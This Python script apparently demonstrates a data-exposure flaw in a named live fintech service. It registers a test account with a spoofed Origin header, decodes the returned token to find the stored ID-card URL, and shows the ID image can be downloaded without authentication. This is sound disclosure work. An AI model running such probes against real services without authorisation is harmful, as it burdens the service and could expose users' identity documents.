import json, time, base64, hashlib, urllib.request, urllib.error

API="https://fintserver.onrender.com/api/v1"; ORIGIN="https://www.fintrage.com.ng"
TS=int(time.time()); EMAIL=f"qa-doc-demo-{TS}@example.com"; PHONE="+23490"+str(TS)[-8:]
PW="Fintrage2024!"
raw=open("/tmp/opencode/demo/sample-id.png","rb").read()
b64="data:image/png;base64,"+base64.b64encode(raw).decode()

def post(path,payload):
    r=urllib.request.Request(f"{API}/{path}",data=json.dumps(payload).encode(),method="POST",
        headers={"Content-Type":"application/json","Origin":ORIGIN})
    try:
        with urllib.request.urlopen(r,timeout=40) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()

reg={"fullName":"QA Document Exposure Demo","email":EMAIL,"gender":"Male","natureOfWork":"employed",
 "placeOfWork":"QA Audit","dateOfBirth":"01/01/1990","phoneNumber":PHONE,"address":"1 QA Street",
 "city":"Lagos","state":"Lagos","country":"Nigeria","postalCode":"100001","password":PW,
 "bvn":"00000000000","idCard":b64}

print("local sample-id.png  sha256:", hashlib.sha256(raw).hexdigest()[:32], "| bytes:", len(raw))
c,r=post("registration",reg)
print("register:",c)
tok=json.loads(r)["activationToken"]
pad=lambda s:s+"="*(-len(s)%4)
pl=json.loads(base64.urlsafe_b64decode(pad(tok.split(".")[1])))
url=pl["user"]["idCard"]["url"]
print("stored public URL:", url)

print("\n--- fetching with NO cookies, NO auth headers ---")
req=urllib.request.Request(url, headers={"User-Agent":"Mozilla/5.0"})
with urllib.request.urlopen(req,timeout=30) as resp:
    body=resp.read()
    print("HTTP", resp.status)
    print("content-type:", resp.headers.get("Content-Type"))
    print("content-length:", resp.headers.get("Content-Length"))
    print("cache-control:", resp.headers.get("Cache-Control"))
    print("server:", resp.headers.get("Server"))
    print("bytes downloaded:", len(body))
    print("sha256:", hashlib.sha256(body).hexdigest()[:32])
    print("MATCHES UPLOADED FILE:", hashlib.sha256(body).hexdigest()==hashlib.sha256(raw).hexdigest())

json.dump({"email":EMAIL,"url":url,"sha":hashlib.sha256(raw).hexdigest()},open("/tmp/opencode/demo/doc_demo.json","w"))
